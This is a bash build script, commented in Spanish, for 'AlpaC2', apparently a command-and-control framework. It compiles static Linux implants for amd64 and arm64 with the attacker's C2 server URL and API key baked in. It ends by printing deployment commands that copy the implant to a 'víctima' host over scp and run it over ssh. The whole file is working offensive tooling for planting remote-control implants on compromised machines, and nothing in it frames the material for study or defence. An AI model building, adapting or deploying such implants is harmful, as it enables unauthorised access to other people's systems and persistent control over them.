#!/usr/bin/env bash
# AlpaC2 — Linux implant build script
# Produce binarios estáticos (CGO_ENABLED=0) sin dependencias en el target.
#
# USO:
#   C2_URL=http://<TU_IP_PUBLICA>:8080 C2_KEY="$C2_KEY" bash build.sh
#   C2_URL=http://<TU_IP_PUBLICA>:8080 C2_KEY=mi_clave bash build.sh
#
# La IP y la key quedan bakeadas dentro del binario.
# No se necesita ningún archivo de configuración en la víctima.

set -e
cd "$(dirname "$0")"

URL="${C2_URL:-http://127.0.0.1:8080}"
: "${C2_KEY:?Set C2_KEY to your private API key before building}"
KEY="$C2_KEY"
DIST="../../dist"
LDFLAGS="-s -w -X main.C2URL=${URL} -X main.APIKey=${KEY}"

mkdir -p "$DIST"

echo "[*] Building Linux amd64..."
CGO_ENABLED=0 GOOS=linux GOARCH=amd64 \
  go build -ldflags="$LDFLAGS" -trimpath -o "${DIST}/implant_linux_amd64" .

echo "[*] Building Linux arm64..."
CGO_ENABLED=0 GOOS=linux GOARCH=arm64 \
  go build -ldflags="$LDFLAGS" -trimpath -o "${DIST}/implant_linux_arm64" .

echo ""
echo "[+] AlpaC2 implants en ${DIST}/"
ls -lh "${DIST}"/implant_linux_*
echo ""
echo "    IP del C2 bakeada: ${URL}"
echo ""
echo "    Despliegue en víctima:"
echo "      scp ${DIST}/implant_linux_amd64 usuario@IP_VICTIMA:/tmp/"
echo "      ssh usuario@IP_VICTIMA 'chmod +x /tmp/implant_linux_amd64 && /tmp/implant_linux_amd64'"
